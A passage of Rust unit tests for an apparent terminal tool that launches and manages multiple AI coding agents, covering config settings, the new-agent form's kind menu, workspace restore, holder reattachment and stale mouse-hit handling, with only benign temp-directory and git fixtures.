        app.change_setting(Row::NerdFont, true);
        assert!(app.config.ui.nerd_font && file().contains("[ui]\nnerd_font = true\n"));
        app.change_setting(Row::NerdFont, true);
        assert!(!app.config.ui.nerd_font && file().contains("[ui]\nnerd_font = false\n"), "a line of yours stays, set back");
        app.change_setting(Row::Strip, true);
        assert_eq!(app.config.strip.color, Some(Paint::Theme("orange")), "on from the theme's red");
        assert!(file().contains("[strip]\ncolor = \"orange\"\n"));
        app.change_setting(Row::Strip, false);
        app.change_setting(Row::NewAgent, true);
        assert_eq!(app.config.new.agent, Some(Kind::Codex));
        app.change_setting(Row::NewAgent, false);
        app.change_setting(Row::NewAgent, false);
        assert_eq!(app.config.new.agent, None, "back past claude: the one started last");
        assert!(file().contains("agent = \"last\""));
        app.change_setting(Row::NewWorktree, true);
        app.change_setting(Row::Restore, true);
        assert_eq!(app.config.workspace.restore, Restore::Always);
        let c = crate::config::parse(&file(), Path::new("/")).unwrap();
        assert_eq!((c.new.worktree, c.workspace.restore, c.strip.color), (true, Restore::Always, Some(Paint::Theme("red"))), "{}", file());
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn new_agents_start_as_the_settings_say() {
        let mut app = test_app();
        let form = |app: &App| match &app.modal {
            Some(Modal::New(f)) => (f.kind, f.worktree),
            _ => panic!("no form"),
        };
        app.open_new();
        assert_eq!(form(&app), (Kind::Claude, false));
        app.config.new = crate::config::NewAgent { agent: Some(Kind::Grok), worktree: true, ..Default::default() };
        app.open_new();
        assert_eq!(form(&app), (Kind::Grok, true));
        app.config.new.agent = None;
        app.open_new();
        assert_eq!(form(&app).0, Kind::Claude, "none started yet: claude");
    }

    #[test]
    fn the_kind_row_keeps_the_rest_under_more() {
        let mut app = test_app();
        let key = |app: &mut App, code| app.modal_key(KeyEvent::new(code, KeyModifiers::NONE));
        let row = |app: &App| match &app.modal {
            Some(Modal::New(f)) => (f.kind, f.more, f.kind_row().into_iter().map(|(l, _)| l).collect::<Vec<_>>().join(" ")),
            _ => panic!("no form"),
        };
        app.open_new();
        assert_eq!(row(&app), (Kind::Claude, false, "claude codex shell custom more ▸".into()));
        for _ in 0..3 {
            key(&mut app, KeyCode::Right);
        }
        assert_eq!(row(&app), (Kind::Custom, false, "claude codex shell custom more ▸".into()));
        // Onto more: it opens in place, on its first kind.
        key(&mut app, KeyCode::Right);
        assert_eq!(row(&app), (Kind::Grok, true, "grok opencode cursor copilot muse gemini antigravity amp".into()));
        key(&mut app, KeyCode::Char('l'));
        assert_eq!(row(&app).0, Kind::OpenCode);
        // Off the row, it folds away with the kind chosen in its place.
        key(&mut app, KeyCode::Tab);
        assert_eq!(row(&app), (Kind::OpenCode, false, "claude codex shell custom opencode ▸".into()));
        // Back on the row, ←→ carry on from there.
        key(&mut app, KeyCode::BackTab);
        key(&mut app, KeyCode::Left);
        assert_eq!(row(&app), (Kind::Grok, true, "grok opencode cursor copilot muse gemini antigravity amp".into()));
        key(&mut app, KeyCode::Char('h'));
        assert_eq!(row(&app), (Kind::Custom, false, "claude codex shell custom more ▸".into()), "back out of more");
        // Round at the ends: from claude to more's last, and from it to claude.
        key(&mut app, KeyCode::Char('c'));
        key(&mut app, KeyCode::Left);
        assert_eq!(row(&app), (Kind::Amp, true, "grok opencode cursor copilot muse gemini antigravity amp".into()));
        key(&mut app, KeyCode::Char(' '));
        assert_eq!(row(&app), (Kind::Claude, false, "claude codex shell custom more ▸".into()));
        // Enter launches the kind chosen, one of more's too.
        let Some(Modal::New(f)) = &mut app.modal else { panic!("no form") };
        f.kind = Kind::OpenCode;
        f.dir = TextInput::new("/nonexistent-folder");
        // An Enter before the edited destination is drawn must do nothing.
        key(&mut app, KeyCode::Enter);
        assert!(matches!(&app.modal, Some(Modal::New(f)) if f.error.is_none() && f.create.is_none()));
        let shown = draw_at(&mut app, 120, 30);
        assert!(shown.contains("opencode ▸") && shown.contains("Direct edits in /nonexistent-folder") && shown.contains("enter launch"), "{shown}");
        key(&mut app, KeyCode::Enter);
        let Some(Modal::New(f)) = &app.modal else { panic!("the form stays open") };
        assert_eq!((f.kind, f.error.as_deref()), (Kind::OpenCode, Some("folder not found: /nonexistent-folder · enter again to create it")), "it tried to launch");

        // Opening on one of more's ([new] agent, or the one started last):
        // in sight from the start.
        app.config.new.agent = Some(Kind::OpenCode);
        app.open_new();
        assert_eq!(row(&app), (Kind::OpenCode, false, "claude codex shell custom opencode ▸".into()));

        // [new] kinds picks the main row, in its order; the rest, any kind
        // added later among them, are more's.
        app.config.new = crate::config::parse("[new]\nkinds = [\"claude\", \"codex\", \"opencode\", \"shell\"]\nagent = \"custom\"\n", Path::new("/")).unwrap().new;
        app.open_new();
        assert_eq!(row(&app), (Kind::Custom, false, "claude codex opencode shell custom ▸".into()));
        key(&mut app, KeyCode::Right);
        assert_eq!(row(&app), (Kind::Claude, false, "claude codex opencode shell more ▸".into()), "custom was more's last");
        let Some(Modal::New(f)) = &app.modal else { panic!("no form") };
        assert_eq!(f.more_kinds(), [Kind::Grok, Kind::Cursor, Kind::Copilot, Kind::Muse, Kind::Gemini, Kind::Antigravity, Kind::Amp, Kind::Custom]);
        // Every kind on the main row: nothing under more.
        app.config.new.kinds = Kind::ALL.to_vec();
        app.open_new();
        assert_eq!(row(&app), (Kind::Custom, false, "claude codex grok opencode cursor copilot muse gemini antigravity amp shell custom".into()));
        key(&mut app, KeyCode::Right);
        assert_eq!(row(&app), (Kind::Claude, false, "claude codex grok opencode cursor copilot muse gemini antigravity amp shell custom".into()), "round, with no more to open");
    }

    #[test]
    fn a_saved_workspace_and_the_restore_setting() {
        use crate::config::Restore;
        let mut app = test_app();
        let saved = || Some(crate::state::Saved::new(0, Vec::new()));
        app.pending_restore = saved();
        app.on_attach(PathBuf::from("/"));
        assert!(matches!(app.modal, Some(Modal::Restore(_))), "ask, by default");
        app.modal = None;
        app.config.workspace.restore = Restore::Never;
        app.on_attach(PathBuf::from("/"));
        assert!(app.modal.is_none() && app.pending_restore.is_none(), "never: dropped");
        assert!(app.toast.as_ref().is_some_and(|t| t.text.contains("starting fresh")));
        app.pending_restore = saved();
        app.config.workspace.restore = Restore::Always;
        app.on_attach(PathBuf::from("/"));
        assert!(app.modal.is_none() && app.pending_restore.is_none(), "always: brought back");
        assert!(app.toast.as_ref().is_some_and(|t| t.text.starts_with("restored")));
    }

    #[test]
    fn many_holders_come_back_at_once_each_with_its_own_screen() {
        let dir = std::env::temp_dir().join(format!("trix-test-reattach-many-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        // Ids 1..=6, listed in reverse of where they were (pos), and each
        // with a screen of its own to rebuild.
        let mut holders = Vec::new();
        let mut serving = Vec::new();
        for id in 1..=6u32 {
            let path = dir.join(format!("h{id}.sock"));
            let mut spec = crate::holder::tests::spec("/bin/sh", &["-c", &format!("echo screen-of-{id}; exec cat")]);
            spec.session = crate::session::name().into();
            spec.id = id;
            let meta = crate::agent::Meta { kind: "shell".into(), name: format!("s{id}"), cwd: std::env::temp_dir(), pos: (6 - id) as usize, ..Default::default() };
            spec.meta = serde_json::to_string(&meta).unwrap();
            let held = crate::holder::Held::start(&spec, &path).unwrap();
            serving.push(std::thread::spawn(move || held.serve()));
            let deadline = Instant::now() + Duration::from_secs(5);
            while !String::from_utf8_lossy(&crate::holder::attach(&path).unwrap().replay).contains("screen-of") && Instant::now() < deadline {
                std::thread::sleep(Duration::from_millis(20));
            }
            holders.push((id, path));
        }

        let mut app = test_app();
        assert_eq!(app.reattach_from(holders), 6);
        let names: Vec<&str> = app.agents.iter().map(|a| a.name.as_str()).collect();
        assert_eq!(names, ["s6", "s5", "s4", "s3", "s2", "s1"], "where they were");
        for a in &app.agents {
            let screen = a.screen_text();
            assert!(screen.contains(&format!("screen-of-{}", a.id)), "{}'s own screen: {screen:?}", a.name);
            assert_eq!(screen.matches("screen-of").count(), 1, "and only its own: {screen:?}");
        }
        for id in 1..=6 {
            app.close(id);
        }
        for s in serving {
            s.join().unwrap();
        }
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn holders_come_up_at_once_and_answer_in_order() {
        let dir = std::env::temp_dir().join(format!("trix-test-launch-all-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        // A "holder" that is slower the lower its agent's id, so they come up
        // in the reverse order. Written by a child, as in
        // `a_holder_too_slow_to_start_is_stopped` (ETXTBSY).
        let exe = dir.join("fake-holder");
        let script = "#!/bin/sh\nid=$(cat | sed 's/.*\"id\":\\([0-9]*\\).*/\\1/')\nsleep 0.$(( 7 - id ))\necho '{\"Up\":{\"pid\":'$$'}}'\n";
        let wrote = Command::new("/bin/sh").args(["-c", "printf '%s' \"$1\" > \"$0\" && chmod 755 \"$0\""]).arg(&exe).arg(script).status().unwrap();
        assert!(wrote.success());
        let (tx, _rx) = std::sync::mpsc::channel();
        let integrations = crate::hooks::Integrations::default();
        let planned: Vec<crate::agent::Planned> = (1..=6)
            .map(|id| {
                let spec = Spawn { kind: Kind::Shell, name: format!("s{id}"), cwd: std::env::temp_dir(), command: None, prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() };
                Agent::plan(id, spec, (80, 24), tx.clone(), Path::new("/nonexistent.sock"), &integrations, &exe, true).unwrap()
            })
            .collect();
        // One that didn't plan keeps its place, with no answer.
        let mut slots: Vec<Option<&crate::agent::Planned>> = planned.iter().map(Some).collect();
        slots.insert(2, None);
        let started = Instant::now();
        let answers = launch_all(&exe, &slots);
        // 0.6 s for the slowest, 2.1 s one after another.
        assert!(started.elapsed() < Duration::from_millis(1500), "at once: {:?}", started.elapsed());
        assert!(answers[2].is_none());
        let ids: Vec<String> = answers
            .iter()
            .flatten()
            .map(|a| a.as_ref().expect("up").0.file_name().unwrap().to_string_lossy().split('.').nth(2).unwrap().to_string())
            .collect();
        assert_eq!(ids, ["1", "2", "3", "4", "5", "6"], "each answer where its agent was");
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn restored_agents_with_the_same_name_get_their_own() {
        let mut app = test_app();
        let shell = |name: &str, pinned| SavedAgent { kind: "shell".into(), name: name.into(), cwd: std::env::temp_dir(), command: None, session: None, pinned, inherited: Vec::new(), family: None };
        app.pending_restore = Some(crate::state::Saved::new(2, vec![shell("web", true), shell("web", false), shell("api", false)]));
        app.config.workspace.restore = crate::config::Restore::Always;
        app.on_attach(PathBuf::from("/"));
        let got: Vec<(&str, bool)> = app.agents.iter().map(|a| (a.name.as_str(), a.pinned)).collect();
        assert_eq!(got, [("web", true), ("web-2", false), ("api", false)]);
        assert_eq!(app.focus, 2, "the saved focus");
        assert!(app.toast.as_ref().is_some_and(|t| t.text.starts_with("restored 3 agents")));
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn the_grid_comes_back_with_the_workspace() {
        let mut app = test_app();
        let shell = |name: &str| SavedAgent { kind: "shell".into(), name: name.into(), cwd: std::env::temp_dir(), command: None, session: None, pinned: false, inherited: Vec::new(), family: None };
        let mut saved = crate::state::Saved::new(1, vec![shell("c"), shell("a"), shell("b")]);
        saved.grid = true;
        app.pending_restore = Some(saved);
        assert!(app.snapshot().grid, "not restored yet: the saved grid is kept");
        app.config.workspace.restore = crate::config::Restore::Always;
        app.on_attach(PathBuf::from("/"));
        assert!(app.view == View::Grid, "back in the grid");
        assert_eq!(app.agents.iter().map(|a| a.name.as_str()).collect::<Vec<_>>(), ["c", "a", "b"], "in the saved order");
        assert_eq!(app.focus, 1);
        assert!(app.snapshot().grid);
        app.view = View::Focus;
        assert!(!app.snapshot().grid, "and forgotten once it's off");
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn skipped_agents_during_restore_stay_in_snapshot() {
        let mut app = test_app();
        let gone = std::env::temp_dir().join(format!("trix-missing-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&gone);
        let ext = SavedAgent {
            kind: "claude".into(),
            name: "ext".into(),
            cwd: gone.clone(),
            command: Some("--model claude-opus-5-5".into()),
            session: Some("11111111-2222-4333-8444-555555555555".into()),
            pinned: true,
            inherited: Vec::new(),
            family: None,
        };
        let ok = SavedAgent {
            kind: "shell".into(),
            name: "ok".into(),
            cwd: std::env::temp_dir(),
            command: None,
            session: None,
            pinned: false,
            inherited: Vec::new(),
            family: None,
        };
        app.pending_restore = Some(crate::state::Saved::new(0, vec![ok, ext.clone()]));
        app.config.workspace.restore = crate::config::Restore::Always;
        app.on_attach(PathBuf::from("/"));

        assert_eq!(app.agents.len(), 1);
        assert!(app.toast.as_ref().is_some_and(|t| t.text.contains("skipped ext (folder gone)")));
        let snap = app.snapshot();
        assert_eq!(snap.agents.len(), 2, "the skipped agent must not be dropped from the next save");
        let kept = snap.agents.iter().find(|a| a.name == "ext").expect("ext still saved");
        assert_eq!((&kept.cwd, &kept.command, &kept.session, kept.pinned), (&ext.cwd, &ext.command, &ext.session, true));
        assert_eq!(app.saved_unopened().map(|a| a.name.as_str()).collect::<Vec<_>>(), ["ext"], "unrestored agents stay visible to worktree protection");

        // If an agent with the same name and folder is opened again, snapshot() must not duplicate it.
        std::fs::create_dir_all(&gone).unwrap();
        let mut reopened = crate::agent::test_agent(Kind::Claude);
        reopened.name = "ext".into();
        reopened.cwd = gone.clone();
        let id = reopened.id;
        app.specs.insert(id, Spawn { kind: Kind::Claude, name: "ext".into(), cwd: gone.clone(), command: None, prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() });
        app.agents.push(reopened);
        assert_eq!(app.snapshot().agents.iter().filter(|a| a.name == "ext").count(), 1, "reopened agent must not be duplicated in snapshot");
        let _ = std::fs::remove_dir_all(&gone);
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn a_new_scrollback_reaches_the_panes_open_now() {
        let mut app = test_app();
        app.agents.push(crate::agent::test_agent(Kind::Shell));
        let history = |app: &App| app.agents[0].term.lock().grid().history_size();
        let mut p: alacritty_terminal::vte::ansi::Processor = alacritty_terminal::vte::ansi::Processor::new();
        p.advance(&mut *app.agents[0].term.lock(), "x\r\n".repeat(300).as_bytes());
        assert!(history(&app) > 200);
        app.apply_config(crate::config::parse("[ui]\nscrollback = 50\n", Path::new("/")));
        assert_eq!((app.config.ui.scrollback, history(&app)), (50, 50));
        assert!(app.toast.as_ref().is_some_and(|t| t.text == "config reloaded"));
        app.agents[0].shutdown();
    }

    #[test]
    fn panes_left_to_the_terminal_leave_the_agents_their_themes() {
        let mut app = test_app();
        app.theme_source = ThemeSource::File("/x/colors.toml".into());
        app.sync_agent_themes();
        assert!(app.integrations.themed);
        app.apply_config(crate::config::parse("[theme]\npanes = false\n", Path::new("/")));
        assert!(!app.paints_panes() && !app.integrations.themed, "Grok and OpenCode as they are");
        assert_eq!(crate::theme::claude_theme(app.paints_panes(), &app.theme), None, "and Claude");
    }

    #[test]
    fn on_offer_clears_stale_dialog_hits_so_keep_click_does_not_clean() {
        crate::worktree::pretend_nobody();
        let (mut app, id, _dir, wt) = closing_in_worktree("offer-stale-hit");
        app.ask_close(id);
        app.dialog_hidden.set(false);
        let keep_rect = Rect::new(20, 10, 8, 1);
        // Before the offer arrives, 2 buttons are drawn: Button(1) is "keep".
        app.hits.dialog.push((keep_rect, DialogHit::Button(1)));
        answer_check(&mut app, &[&wt]);
        assert_eq!(app.close_buttons(), CLOSE_REMOVE_BUTTONS);
        assert!(app.hits.dialog.is_empty(), "stale 2-button hits must be cleared");
        // Clicking the old "keep" rect before redraw must not trigger close_and_clean.
        app.dialog_mouse(MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 22,
            row: 10,
            modifiers: KeyModifiers::NONE,
        });
        assert_eq!(app.agents.len(), 1, "agent must not be closed by stale hit");
        assert!(wt.exists(), "worktree must not be cleaned by stale hit");
        stop_all(&app);
    }

    #[test]
    fn restart_keeps_spend_pinned_family_and_managed_by() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Custom);
        a.name = "worker".into();
        a.number = 3;
        a.pinned = true;
        a.family = Some("worker-fam".into());
        a.managed_by = Some("alpha dog".into());
        a.spend = spend_of("claude-opus-5-5", 100_000, 10_000);
        let old_id = a.id;
        app.next_id = old_id + 1;
        app.specs.insert(
            old_id,
            Spawn {
                kind: Kind::Custom,
                name: "worker".into(),
                cwd: std::env::temp_dir(),
                command: Some("exec sleep 60".into()),
                prompt: None,
                branch_note: None,
                resume: None,
                fork: false,
                runtime: Default::default(),
            },
        );
        app.agents.push(a);
        app.restart(0);
        assert_eq!(app.agents.len(), 1);
        assert_ne!(app.agents[0].id, old_id);
        assert_eq!(app.agents[0].number, 3);
        assert!(app.agents[0].pinned, "pinned invariant preserved across restart");
        assert_eq!(app.agents[0].family.as_deref(), Some("worker-fam"));
        assert_eq!(app.agents[0].managed_by.as_deref(), Some("alpha dog"));
        assert!(!app.closed_spend.is_empty(), "old spend merged into closed_spend");
        stop_all(&app);
    }

    #[test]
    fn review_mouse_ignores_stale_row_hit_after_reload() {
        let mut app = test_app();
        let dir = std::env::temp_dir().join(format!("trix-review-stale-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let git = |args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(&dir)
                .args(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "git {args:?}");
        };
        git(&["init", "-q", "-b", "main"]);
        std::fs::write(dir.join("a.txt"), "one\n").unwrap();
        git(&["add", "."]);
        git(&["commit", "-q", "-m", "init"]);
        std::fs::write(dir.join("a.txt"), "one\ntwo\n").unwrap();

        let rev = crate::review::Review::open(1, &dir).unwrap();
        let len = rev.lines.len();
        assert!(len > 0);
        app.modal = Some(Modal::Review(Box::new(rev)));
        app.hits.review = Some(Rect::new(0, 0, 80, 24));
        app.hits.review_rows.push((Rect::new(0, 5, 80, 1), len + 50));
        // Stale out-of-bounds hit must be ignored.
        app.review_mouse(MouseEvent {
            kind: MouseEventKind::Down(MouseButton::Left),
            column: 5,
            row: 5,
            modifiers: KeyModifiers::NONE,
        });
        if let Some(Modal::Review(r)) = &app.modal {
            assert!(r.cursor < r.lines.len(), "cursor must stay within bounds: {} vs {}", r.cursor, r.lines.len());
        }
        // Pressing 'r' to reload clears review_rows hits.
        app.review_key(KeyEvent::new(KeyCode::Char('r'), KeyModifiers::NONE));
        assert!(app.hits.review_rows.is_empty(), "reload must clear stale review row hits");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
